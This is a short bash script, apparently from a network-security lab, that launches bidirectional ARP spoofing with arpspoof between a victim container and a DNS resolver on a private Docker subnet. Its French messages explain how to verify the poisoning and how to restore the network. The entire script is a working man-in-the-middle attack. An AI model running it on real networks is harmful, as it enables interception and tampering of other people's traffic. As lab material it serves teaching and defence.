#!/usr/bin/env bash
set -euo pipefail

IFACE="${IFACE:-eth1}"
VICTIM="172.20.0.10"
RESOLVER="172.20.0.53"

echo "[*] ARP spoofing bidirectionnel : $VICTIM <-> $RESOLVER"

arpspoof -i "$IFACE" -t "$VICTIM" "$RESOLVER" >/tmp/arpspoof1.log 2>&1 &
echo $! > /tmp/arpspoof1.pid

arpspoof -i "$IFACE" -t "$RESOLVER" "$VICTIM" >/tmp/arpspoof2.log 2>&1 &
echo $! > /tmp/arpspoof2.pid

sleep 1
echo "[+] Attive. Sur lab-host : docker exec victim ip neigh"
echo "[+] La MAC de $RESOLVER doit etre celle de Kali."
echo "[+] Arret : sudo bash scripts/restore.sh"
